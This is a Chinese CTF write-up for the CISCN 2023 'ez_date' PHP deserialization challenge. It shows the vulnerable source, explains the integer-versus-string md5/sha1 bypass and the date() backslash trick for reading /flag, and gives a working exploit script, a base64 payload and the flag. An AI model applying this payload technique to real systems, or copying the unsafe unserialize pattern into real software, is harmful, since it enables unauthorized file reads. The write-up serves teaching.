---
title: "[CISCN 2023 华北] ez_date：md5/sha1 数值字符串绕过 + date() 转义读 flag"
date: 2026-12-18 15:19:00 +0800
categories: [CTF竞赛]
tags: [CTF, PHP反序列化, md5绕过, sha1绕过, 弱比较, date函数, 命令执行, WP]
---

{% raw %}
CISCN 2023 华北赛区的 PHP 反序列化题，__wakeup 里把数组绕过这条路堵死了（is_array 检查），改用整数和字符串的类型转换差异绕过，再借 date() 函数的转义特性读 flag。第一道坎要求 a !== b 但 md5(a)===md5(b) 且 sha1(a)===sha1(b)：md5()/sha1() 的形参是 string，传整数时 PHP 会先转成字符串再算哈希，所以整数 1 和字符串 '1' 的 md5、sha1 完全相等，而 !== 因为类型不同依然成立，绕过成功。第二道坎是 file 参数：源码用 $content=date($this->file) 生成内容，date() 会把格式串里的反斜杠当转义符吃掉，把 file 设成 /f\l\a\g 就能还原成 /flag，再经 preg_replace 去掉换行、file_get_contents 读出。文章给出完整类定义、exp、base64 编码后的 payload，flag NSSCTF{e6c0e134-4b11-4333-b619-bdaa21064f10}。

## [CISCN 2023 华北]ez_date
```
 <?php
error_reporting(0);
highlight_file(__FILE__);
class date{
    public $a;
    public $b;
    public $file;
    public function __wakeup()
    {
        if(is_array($this->a)||is_array($this->b)){
            die('no array');
        }
        if( ($this->a !== $this->b) && (md5($this->a) === md5($this->b)) && (sha1($this->a)=== sha1($this->b)) ){
            $content=date($this->file);
            $uuid=uniqid().'.txt';  //生成一个不会重名的文件名，最终得到形如 6b24d9e11868e.txt 的字符串。
            file_put_contents($uuid,$content); //把 $content 的内容写进名为 $uuid 的文件里
            $data=preg_replace('/((\s)*(\n)+(\s)*)/i','',file_get_contents($uuid));
            echo file_get_contents($data);
        }
        else{
            die();
        }
    }
}

unserialize(base64_decode($_GET['code']));
```
这个把数组绕过给过滤了
在反序列化的时候会自动触发这个类中的wakeup方法
那么就利用数字和字符串的特点进行绕过
因为 md5()、sha1() 的参数类型是 string，你在调用它们时传入一个整数，PHP 会先把它自动转成字符串，再计算哈希。12 被转成 "12"，1 被转成 "1"，和直接传字符串得到的是同样的输入
正则
```
 $data=preg_replace('/((\s)*(\n)+(\s)*)/i','',file_get_contents($uuid));
(\s)*: 匹配零个或者多个空白字符 空格 制表符 换页符
(\n)+: 匹配一个或多个换行符
/i : 匹配时不区分大小写
把上面匹配到的内容全部置换为空
```
有这个data函数，可以转义把`/f\l\a\g` 转换成`/flag`
exp
```
 <?php
error_reporting(0);
highlight_file(__FILE__);
class date{
    public $a;
    public $b;
    public $file;
    public function __wakeup()
    {
        if(is_array($this->a)||is_array($this->b)){
            die('no array');
        }
        if( ($this->a !== $this->b) && (md5($this->a) === md5($this->b)) && (sha1($this->a)=== sha1($this->b)) ){
            $content=date($this->file);
            $uuid=uniqid().'.txt';  //生成一个不会重名的文件名，最终得到形如 6b24d9e11868e.txt 的字符串。
            file_put_contents($uuid,$content); //把 $content 的内容写进名为 $uuid 的文件里
            $data=preg_replace('/((\s)*(\n)+(\s)*)/i','',file_get_contents($uuid));
            echo file_get_contents($data);
        }
        else{
            die();
        }
    }
}
$A = new date();
$A ->a = 1;
$A ->b = '1';
$A ->file = '/f\l\a\g';
echo base64_encode(serialize($A));
```
输出
```
Tzo0OiJkYXRlIjozOntzOjE6ImEiO2k6MTtzOjE6ImIiO3M6MToiMSI7czo0OiJmaWxlIjtzOjg6Ii9mXGxcYVxnIjt9
```
![image-20261218151917-g1hht0h](https://toxic1-sudo.github.io/assets/posts/ciscn2023-ez-date-md5-sha1-bypass/image-20261218151917-g1hht0h.png)
```
NSSCTF{e6c0e134-4b11-4333-b619-bdaa21064f10}
```
{% endraw %}
